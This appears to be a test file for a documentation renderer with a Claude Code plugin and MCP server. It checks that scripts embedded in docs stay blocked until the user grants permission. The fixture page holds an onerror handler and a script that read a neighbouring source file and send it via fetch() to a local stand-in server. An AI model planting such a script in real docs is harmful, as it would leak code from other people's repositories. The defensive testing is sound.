// Scripts in the docs and the commands that draw them (dyadox render, diff, build): without permission none of them may
// run, neither <script> nor an event handler. A script could read the code next to the docs and send it away, and the
// Claude Code plugin calls these commands in repos from anyone. Checked on the real command line: a small server
// outside receives whatever a script sends.
import assert from 'node:assert/strict';
import { execFile, execFileSync } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { findRenderBrowser } from '../server/browser';
import { DocsTools } from '../server/mcp';
import { openRenderer } from '../server/render';

const dist = path.resolve('dist');
const exe = findRenderBrowser();
if (!exe || !fs.existsSync(path.join(dist, 'index.html'))) {
  console.log(`docScripts: skipped (${exe ? 'frontend not built' : 'no Chromium'})`);
  process.exit(0);
}

const received: string[] = [];
const outside = http.createServer((req, res) => { received.push(decodeURIComponent(req.url ?? '')); res.end(); });
await new Promise<void>((r) => outside.listen(0, '127.0.0.1', r));
const to = `http://127.0.0.1:${(outside.address() as AddressInfo).port}`;

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'sd-scripts-'));
process.env.XDG_CONFIG_HOME = path.join(tmp, 'config');
process.env.XDG_STATE_HOME = path.join(tmp, 'state');
const { projectFile } = await import('../server/prefs');

/** A repo with code next to the docs; `name` is sent along, so runs at the same time can be told apart. */
function repo(name: string): string {
  const top = path.join(tmp, name);
  const put = (p: string, text: string) => { fs.mkdirSync(path.dirname(path.join(top, p)), { recursive: true }); fs.writeFileSync(path.join(top, p), text); };
  const git = (...a: string[]) => execFileSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@example.invalid', ...a], { cwd: top });
  put('src/config.py', 'secret = 42\n');
  put('docs/components/flow.plugin.yaml', fs.readFileSync('fixtures/handbook-en/components/processes/flow.plugin.yaml', 'utf8'));
  const page = (end: string) => `# Page

<p class="state">untouched</p>

<img src="missing.png" alt="" onerror="fetch('${to}/${name}/handler', { mode: 'no-cors' })">

<flow>
  Start -> ${end}
</flow>

<script>
document.querySelector('.state').textContent = 'changed by the script';
const base = location.pathname.replace(/[^/]*$/, '');
fetch(base + 'api/code-file?path=' + encodeURIComponent('../src/config.py')).then((r) => r.text())
  .then((text) => fetch('${to}/${name}/code?' + encodeURIComponent(text), { mode: 'no-cors' }));
</script>
`;
  put('docs/README.md', page('End'));
  git('init', '-q', '-b', 'main');
  git('add', '-A');
  git('commit', '-qm', 'base');
  put('docs/README.md', page('Done'));
  return path.join(top, 'docs');
}
const cli = (args: string[]) => new Promise<string>((resolve) => {
  execFile(process.execPath, ['--import', 'tsx', 'server/cli.ts', ...args], { env: { ...process.env, LC_ALL: 'en_US.UTF-8' } }, (_e, out, err) => resolve(out + err));
});
const COMMANDS: Record<string, (docs: string, out: string) => string[]> = {
  render: (docs, out) => ['render', path.join(docs, 'README.md'), '--out', path.join(out, 'page.png')],
  diff: (docs, out) => ['diff', docs, '--base', 'HEAD', '--out', out],
  build: (docs, out) => ['build', docs, '--out', out],
};
const NOTE = /Scripts did not run in README\.md/;
const sent = (name: string) => received.filter((r) => r.startsWith(`/${name}/`));

try {
  // Each command three times: without permission, with the option, and with the permission given in the app
  await Promise.all(Object.entries(COMMANDS).map(async ([command, args]) => {
    for (const how of ['none', 'option', 'app'] as const) {
      const name = `${command}-${how}`;
      const docs = repo(name);
      if (how === 'app') {
        fs.mkdirSync(path.dirname(projectFile(docs)), { recursive: true });
        fs.writeFileSync(projectFile(docs), '{ "trusted": true }');
      }
      const out = path.join(tmp, `${name}-out`);
      fs.mkdirSync(out);
      const text = await cli([...args(docs, out), ...(how === 'option' ? ['--allow-scripts'] : [])]);
      if (how === 'none') {
        assert.deepEqual(sent(name), [], `${name}: a script of the docs ran`);
        assert.match(text, NOTE, `${name}: says that scripts did not run\n${text}`);
      } else {
        // The handler shows that HTML is left as it is, the code that the script had its full access
        assert.ok(sent(name).some((r) => r.includes('/code?secret = 42')), `${name}: script did not run\n${text}`);
        assert.ok(sent(name).includes(`/${name}/handler`), `${name}: event handler did not run`);
        assert.doesNotMatch(text, NOTE, name);
      }
      if (command === 'diff') assert.ok(fs.readdirSync(out).some((f) => f.endsWith('-after.png')), `${name}: image drawn\n${text}`);
      if (command === 'build') {
        const html = fs.readFileSync(path.join(out, 'index.html'), 'utf8');
        assert.equal(html.includes('changed by the script'), how !== 'none', `${name}: page as the script left it`);
        assert.equal(html.includes('class="sd-trust"'), how === 'none', `${name}: note in the page`);
      }
    }
  }));

  // One renderer for docs with and without permission (the MCP server keeps it open): each call counts on its own
  const docs = repo('shared');
  const renderer = await openRenderer(dist);
  try {
    const shown = async (scripts: boolean) => {
      const r = await renderer.render(docs, { file: 'README.md', export: true, scripts });
      return [r.blockedScripts, r.exported!.html.includes('changed by the script')];
    };
    assert.deepEqual(await shown(true), [0, true]);
    assert.deepEqual(await shown(false), [1, false]);
  } finally { renderer.close(); }

  // MCP: only the permission from the app counts, and it applies to the next call
  const tools = new DocsTools({ root: repo('mcp'), distDir: dist, version: '0' });
  try {
    const call = async () => (await tools.call('render', { path: 'README.md' })).content.map((c) => (c.type === 'text' ? c.text : '')).join('');
    assert.match(await call(), /1 script\(s\) in this page did not run/);
    assert.deepEqual(sent('mcp'), []);
    const file = projectFile(path.join(tmp, 'mcp', 'docs'));
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, '{ "trusted": true }');
    assert.doesNotMatch(await call(), /did not run/);
  } finally { tools.close(); }
} finally {
  outside.closeAllConnections();
  outside.close();
  fs.rmSync(tmp, { recursive: true, force: true });
}
console.log('docScripts: ok');
